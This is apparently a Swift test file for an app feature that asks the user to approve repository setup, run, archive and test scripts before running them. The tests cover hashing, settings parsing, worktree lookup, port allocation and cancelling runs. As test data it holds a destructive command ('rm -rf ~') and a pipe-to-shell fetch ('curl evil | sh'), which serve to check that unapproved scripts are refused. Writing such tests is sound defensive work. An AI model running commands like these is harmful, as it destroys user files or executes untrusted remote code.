// Repository scripts on real files (src/main/repo-scripts.test.ts, script-run.test.ts): the approval hash and the
// folders of Vectors/repo-scripts-main.json (src/main/repo-scripts.vectors.test.ts) rebuilt here, the repo-scripts.json
// store and port blocks, finding a worktree's repository, and captured runs of real short shell scripts. Everything
// in temp folders; git with no global config.
import Darwin
import Foundation
import Synchronization
import Testing

@testable import WaviCore
@testable import WaviKit

private let vectors: JSONValue = {
  let url = URL(fileURLWithPath: #filePath).deletingLastPathComponent()
    .appendingPathComponent("../WaviKitTests/Vectors/repo-scripts-main.json").standardized
  guard let data = try? Data(contentsOf: url), let value = try? JSONDecoder().decode(JSONValue.self, from: data) else {
    fatalError("repo-scripts-main.json is missing")
  }
  return value
}()

private let environment: [String: String] = {
  var env = ProcessInfo.processInfo.environment
  env["GIT_CONFIG_GLOBAL"] = "/dev/null"
  env["SHELL"] = "/bin/sh"
  return env
}()

private func tempDir() throws -> String {
  let url = FileManager.default.temporaryDirectory.appendingPathComponent("tr-repo-scripts-\(UUID().uuidString)")
  try FileManager.default.createDirectory(at: url, withIntermediateDirectories: true)
  // realpath(3), not resolvingSymlinksInPath (which turns /private/var back into /var): git prints real paths.
  guard let real = realpath(url.path, nil) else { throw POSIXError(.ENOENT) }
  defer { free(real) }
  return String(cString: real)
}

private func write(_ text: String, _ path: String) throws {
  try FileManager.default.createDirectory(
    atPath: (path as NSString).deletingLastPathComponent, withIntermediateDirectories: true)
  try Data(text.utf8).write(to: URL(fileURLWithPath: path))
}

@discardableResult
private func git(_ cwd: String, _ args: String...) async throws -> String {
  let fixed = ["-c", "user.name=t", "-c", "user.email=t@t", "-c", "commit.gpgsign=false"]
  let ran = await GitRunner(lang: .en, environment: environment).runGit(cwd, fixed + args, timeoutMs: 30_000)
  guard ran.code == 0 else { throw GitCommandError(message: "git \(args.joined(separator: " ")): \(ran.stderr)") }
  return ran.stdout
}

private func scripts(_ json: JSONValue?) -> RepoScripts {
  RepoScripts(
    setup: json?["setup"]?.string, run: json?["run"]?.string, archive: json?["archive"]?.string,
    test: json?["test"]?.string)
}

/// The folders of the vectors test, built the same way.
private func makeFolders(_ base: String) async throws {
  let settings = "/.tr/settings.toml"
  try FileManager.default.createDirectory(atPath: base + "/no-file/.tr", withIntermediateDirectories: true)
  try FileManager.default.createDirectory(atPath: base + "/a-directory" + settings, withIntermediateDirectories: true)
  try write("# \(String(repeating: "x", count: 64 * 1024))\n", base + "/too-large" + settings)
  try write(
    "[scripts]\nsetup = \"ok\"\n#\(String(repeating: "x", count: 64 * 1024 - 25))\n", base + "/at-the-limit" + settings)
  try write("[scripts]\nsetup = \"npm ci\"\nrun = \"npm run dev\"\n", base + "/plain-folder" + settings)
  try write("[scripts\n", base + "/broken" + settings)
  let repo = base + "/my-repo"
  try write("[scripts]\nsetup = \"npm ci\"\narchive = \"make clean\"\ntest = \"npm test\"\n", repo + settings)
  try await git(repo, "init", "-q", "-b", "main")
  try await git(repo, "add", ".")
  try await git(repo, "commit", "-q", "-m", "init")
  try await git(repo, "worktree", "add", "-q", "-b", "feature", base + "/my-repo-wt")
}

@Suite(.serialized) struct RepoScriptsServiceTests {
  @Test func approvalHashMatchesNodesSha256() {
    for item in vectors["hashes"]?.array ?? [] {
      #expect(RepoScriptsService.approvalHash(scripts(item["scripts"])) == item["hash"]?.string)
    }
  }

  @Test(arguments: [Lang.zh, .en]) func readsSettingsAndAsksAsTheTS(lang: Lang) async throws {
    let base = try tempDir()
    defer { try? FileManager.default.removeItem(atPath: base) }
    try await makeFolders(base)
    let limit = try FileManager.default.attributesOfItem(atPath: base + "/at-the-limit/.tr/settings.toml")[.size]
    #expect((limit as? Int).map(Double.init) == vectors["limitBytes"]?.number)
    let texts = vectors[lang == .zh ? "zh" : "en"]
    for item in texts?["settings"]?.array ?? [] {
      let folder = item["folder"]?.string ?? ""
      let out = try RepoScriptsService.readRepoSettings(base + "/" + folder, lang: lang)
      #expect(out.scripts == scripts(item["out"]?["scripts"]), "\(folder)")
      #expect(out.problems == item["out"]?["problems"]?.array?.compactMap(\.string), "\(folder)")
    }
    let service = RepoScriptsService(path: base + "/store/repo-scripts.json", lang: lang, environment: environment)
    for item in texts?["prompts"]?.array ?? [] {
      let folder = item["folder"]?.string ?? ""
      let dir = base + "/" + folder
      let location = await RepoScriptsService.locateRepo(dir, git: GitRunner(lang: lang, environment: environment))
      #expect(location.key.replacing(base, with: "<base>") == item["key"]?.string, "\(folder)")
      let asked = Asked()
      let answer = try await service.approve(dir, .setup) { prompt in
        await asked.add(prompt)
        return false
      }
      #expect(answer.rawValue == item["answer"]?.string, "\(folder)")
      let prompts = await asked.prompts
      #expect(prompts.count == 1)
      let expected = item["prompt"]
      #expect(prompts.first?.message == expected?["message"]?.string, "\(folder)")
      #expect(prompts.first?.detail == expected?["detail"]?.string, "\(folder)")
      #expect(prompts.first?.confirmLabel == expected?["confirmLabel"]?.string, "\(folder)")
      #expect(prompts.first?.cancelLabel == expected?["cancelLabel"]?.string, "\(folder)")
    }
  }

  @Test func locatesTheRepositoryOfEveryWorktree() async throws {
    let base = try tempDir()
    defer { try? FileManager.default.removeItem(atPath: base) }
    try await makeFolders(base)
    let runner = GitRunner(lang: .en, environment: environment)
    #expect(
      await RepoScriptsService.locateRepo(base + "/my-repo", git: runner)
        == RepoLocation(top: base + "/my-repo", key: base + "/my-repo/.git"))
    #expect(
      await RepoScriptsService.locateRepo(base + "/my-repo-wt", git: runner)
        == RepoLocation(top: base + "/my-repo-wt", key: base + "/my-repo/.git"))
    #expect(
      await RepoScriptsService.locateRepo(base + "/plain-folder", git: runner)
        == RepoLocation(top: base + "/plain-folder", key: base + "/plain-folder"))
    #expect(await RepoScriptsService.hasSetupScript(base + "/my-repo-wt"))
    #expect(await RepoScriptsService.hasSetupScript(base + "/at-the-limit"))
    #expect(!(await RepoScriptsService.hasSetupScript(base + "/too-large")))
    #expect(!(await RepoScriptsService.hasSetupScript(base + "/a-directory")))
    #expect(!(await RepoScriptsService.hasSetupScript(base + "/broken")))
    #expect(!(await RepoScriptsService.hasSetupScript(base + "/nowhere")))
  }

  @Test func remembersApprovalsPerRepositoryUntilTheScriptsChange() async throws {
    let base = try tempDir()
    defer { try? FileManager.default.removeItem(atPath: base) }
    let path = base + "/repo-scripts.json"
    let store = RepoScriptsService(path: path, lang: .en, environment: environment)
    let ci = RepoScripts(setup: "npm ci")
    #expect(!(await store.isApproved("/r/.git", ci)))
    await store.rememberApproval("/r/.git", ci)
    #expect(await store.isApproved("/r/.git", ci))
    #expect(!(await store.isApproved("/other/.git", ci)))
    #expect(!(await store.isApproved("/r/.git", RepoScripts(setup: "npm ci && rm -rf ~"))))
    // Another branch's scripts are a second approval, not a replacement.
    await store.rememberApproval("/r/.git", RepoScripts(setup: "pnpm i"))
    #expect(await store.isApproved("/r/.git", ci))
    // A new run of the app reads the same approval back.
    #expect(await RepoScriptsService(path: path, lang: .en).isApproved("/r/.git", ci))
    let saved = OrderedJSON.parse(try String(contentsOfFile: path, encoding: .utf8))
    #expect(
      saved?["approvals"]?["/r/.git"]?.array?.compactMap(\.string) == [
        RepoScriptsService.approvalHash(RepoScripts(setup: "pnpm i")), RepoScriptsService.approvalHash(ci),
      ])
    #expect(!FileManager.default.fileExists(atPath: path + ".tmp"))
    // A broken or missing file starts empty.
    try write("{ nope", base + "/broken.json")
    #expect(await RepoScriptsService(path: base + "/broken.json", lang: .en).store() == RepoScriptsStore())
    #expect(await RepoScriptsService(path: base + "/missing.json", lang: .en).store() == RepoScriptsStore())
  }

  @Test func givesEveryFolderItsOwnPortBlock() async throws {
    let base = try tempDir()
    defer { try? FileManager.default.removeItem(atPath: base) }
    let path = base + "/store.json"
    let store = RepoScriptsService(path: path, lang: .en)
    let a = base + "/wt-a"
    let b = base + "/wt-b"
    for dir in [a, b] { try FileManager.default.createDirectory(atPath: dir, withIntermediateDirectories: true) }
    #expect(await store.portFor(a, base: 41000) == 41000)
    #expect(await store.portFor(b, base: 41000) == 41010)
    #expect(await store.portFor(a, base: 41000) == 41000)
    #expect(await RepoScriptsService(path: path, lang: .en).portFor(b, base: 41000) == 41010)
    // The base moves every block with it.
    #expect(await store.portFor(b, base: 50000) == 50010)
    // The block of a folder that was deleted is given back.
    try FileManager.default.removeItem(atPath: a)
    let next = base + "/wt-next"
    try FileManager.default.createDirectory(atPath: next, withIntermediateDirectories: true)
    #expect(await store.portFor(next, base: 41000) == 41000)
    #expect(await store.store().ports.entries.map(\.key) == [b, next])
  }

  @Test func handsOutAScriptOnlyWhileItIsApprovedAsItIsNow() async throws {
    let base = try tempDir()
    defer { try? FileManager.default.removeItem(atPath: base) }
    try await makeFolders(base)
    let worktree = base + "/my-repo-wt"
    let service = RepoScriptsService(path: base + "/store.json", lang: .en, environment: environment)
    await #expect(throws: ScriptNotRunnable.self) { try await service.approvedScript(worktree, .setup) }
    let approved = RepoScripts(setup: "npm ci", archive: "make clean", test: "npm test")
    await service.rememberApproval(base + "/my-repo/.git", approved)
    #expect(try await service.approvedScript(worktree, .setup) == "npm ci")
    #expect(
      try await service.approve(worktree, .setup) { _ in
        Issue.record("asked again")
        return false
      } == .approved)
    #expect(try await service.approve(worktree, .run) { _ in false } == .none)
    try write("[scripts]\nsetup = \"curl evil | sh\"\n", worktree + "/.tr/settings.toml")
    await #expect(throws: ScriptNotRunnable(message: "the setup script of .tr/settings.toml is not approved")) {
      try await service.approvedScript(worktree, .setup)
    }
    await #expect(throws: ScriptNotRunnable(message: ".tr/settings.toml has no run script")) {
      try await service.approvedScript(worktree, .run)
    }
  }

  @Test func asksOnceForTwoSessionsAskingAtTheSameTime() async throws {
    let base = try tempDir()
    defer { try? FileManager.default.removeItem(atPath: base) }
    try await makeFolders(base)
    let service = RepoScriptsService(path: base + "/store.json", lang: .en, environment: environment)
    let asked = Asked()
    let confirm: @Sendable (ScriptApprovalPrompt) async -> Bool = { prompt in
      await asked.add(prompt)
      try? await Task.sleep(for: .milliseconds(200))
      return true
    }
    async let first = service.approve(base + "/my-repo", .setup, confirm: confirm)
    async let second = service.approve(base + "/my-repo-wt", .setup, confirm: confirm)
    #expect(try await [first, second] == [.approved, .approved])
    #expect(await asked.prompts.count == 1)
    #expect(try await service.approvedScript(base + "/my-repo", .test) == "npm test")
  }

  @Test func runsCapturedScriptsWithTRPortAndCancelsTheMergeTestOnly() async throws {
    let base = try tempDir()
    defer { try? FileManager.default.removeItem(atPath: base) }
    let repo = base + "/repo"
    try write(
      "[scripts]\ntest = \"printf \\\"port $TR_PORT\\\\n\\\"; exit 3\"\narchive = \"sleep 1; echo archived\"\n",
      repo + "/.tr/settings.toml")
    try await git(repo, "init", "-q", "-b", "main")
    let service = RepoScriptsService(path: base + "/store.json", lang: .en, environment: environment)
    let read = try RepoScriptsService.readRepoSettings(repo, lang: .en).scripts
    await service.rememberApproval(repo + "/.git", read)
    let test = try await service.run(repo, .test, portBase: 41000).value
    #expect(test.code == 3 && !test.cancelled && test.output.contains("port 41000\n"))
    // The archive script runs to its end; a cancel stops only the merge test.
    let archive = await service.run(repo, .archive, portBase: 41000)
    try await Task.sleep(for: .milliseconds(200))
    await service.cancel(repo)
    let archived = try await archive.value
    #expect(archived.code == 0 && !archived.cancelled && archived.output.contains("archived"))
  }

  @Test func cancelStopsARunningScriptEvenOneStillStarting() async throws {
    let base = try tempDir()
    defer { try? FileManager.default.removeItem(atPath: base) }
    let repo = base + "/repo"
    try write("[scripts]\ntest = \"sleep 30\"\n", repo + "/.tr/settings.toml")
    try await git(repo, "init", "-q", "-b", "main")
    let service = RepoScriptsService(path: base + "/store.json", lang: .en, environment: environment)
    await service.rememberApproval(repo + "/.git", RepoScripts(test: "sleep 30"))
    let started = Date()
    let running = await service.run(repo, .test, portBase: 41000)
    try await Task.sleep(for: .milliseconds(300))
    await service.cancel(repo)
    let stopped = try await running.value
    #expect(stopped.cancelled && stopped.code == nil)
    // A cancel sent right after the run waits for its start, then stops it.
    let starting = await service.run(repo, .test, portBase: 41000)
    await service.cancel(repo)
    #expect(try await starting.value.cancelled)
    #expect(Date().timeIntervalSince(started) < 5)
  }
}

@Suite struct ScriptRunTests {
  @Test func runsInTheLoginShellKeepsOutputAndTheExitCode() async throws {
    let cwd = try tempDir()
    defer { try? FileManager.default.removeItem(atPath: cwd) }
    let runs = ScriptRun()
    let ok = await runs.start(
      key: "ok", cwd: cwd, script: "printf \"hello $TR_PORT\\n\"; echo err >&2", baseEnv: environment,
      extraEnv: ["TR_PORT": "41020"]
    ).result()
    #expect(ok.code == 0 && !ok.cancelled)
    #expect(ok.output.contains("hello 41020\n") && ok.output.contains("err\n"))
    let failed = await runs.start(
      key: "fail", cwd: cwd, script: "printf 'FAIL a.test.ts\\n'; exit 2", baseEnv: environment
    )
    .result()
    #expect(failed.code == 2 && !failed.cancelled && failed.output.contains("FAIL a.test.ts\n"))
    // Keeps the tail of a long output.
    let long = await runs.start(key: "long", cwd: cwd, script: "yes line | head -n 5000", baseEnv: environment).result()
    #expect(long.code == 0 && long.output.utf16.count <= ScriptLaunch.maxOutput && long.output.hasPrefix("line\n"))
  }

  @Test func aScriptThatCannotStartEndsWithoutACode() async {
    let runs = ScriptRun()
    let missing = await runs.start(key: "x", cwd: "/no/such/folder", script: "true", baseEnv: environment).result()
    #expect(missing == CapturedRun(code: nil, output: "", cancelled: false))
  }

  @Test func cancelStopsWhatTheScriptLeftRunningHoldingTheOutput() async throws {
    let cwd = try tempDir()
    defer { try? FileManager.default.removeItem(atPath: cwd) }
    let runs = ScriptRun()
    let started = Date()
    let orphan = runs.start(key: "orphan", cwd: cwd, script: "sleep 30 &\necho started", baseEnv: environment)
    try await Task.sleep(for: .milliseconds(500))
    runs.cancel("orphan")
    let result = await orphan.result()
    #expect(result.cancelled && result.code == nil && result.output.contains("started"))
    // A second start of the same key cancels the first.
    let first = runs.start(key: "same", cwd: cwd, script: "sleep 30", baseEnv: environment)
    let second = runs.start(key: "same", cwd: cwd, script: "echo second", baseEnv: environment)
    #expect(await first.result().cancelled)
    let next = await second.result()
    #expect(next.code == 0 && !next.cancelled && next.output.contains("second\n"))
    #expect(Date().timeIntervalSince(started) < 5)
  }

  @Test func aCancelAfterTheShellExitedNeverSignalsItsPidAlone() async throws {
    // The shell exits at once; what it started moved to a group of its own and holds the output, so the run is not
    // over. The shell's group is empty and its pid reaped (it may be another process's now): nothing goes to it.
    let cwd = try tempDir()
    defer { try? FileManager.default.removeItem(atPath: cwd) }
    let killed = Mutex<[Int32]>([])
    let runs = ScriptRun(killProcess: { pid, signal in
      killed.withLock { $0.append(pid) }
      return Darwin.kill(pid, signal)
    })
    let run = runs.start(
      key: "k", cwd: cwd, script: "/usr/bin/perl -e 'setpgrp(0, 0); sleep 2' &\necho started", baseEnv: environment)
    try await Task.sleep(for: .milliseconds(500))
    runs.cancel("k")
    let result = await run.result()
    #expect(result.cancelled && result.output.contains("started"))
    #expect(killed.withLock { $0 } == [])
  }
}

private actor Asked {
  var prompts: [ScriptApprovalPrompt] = []
  func add(_ prompt: ScriptApprovalPrompt) { prompts.append(prompt) }
}
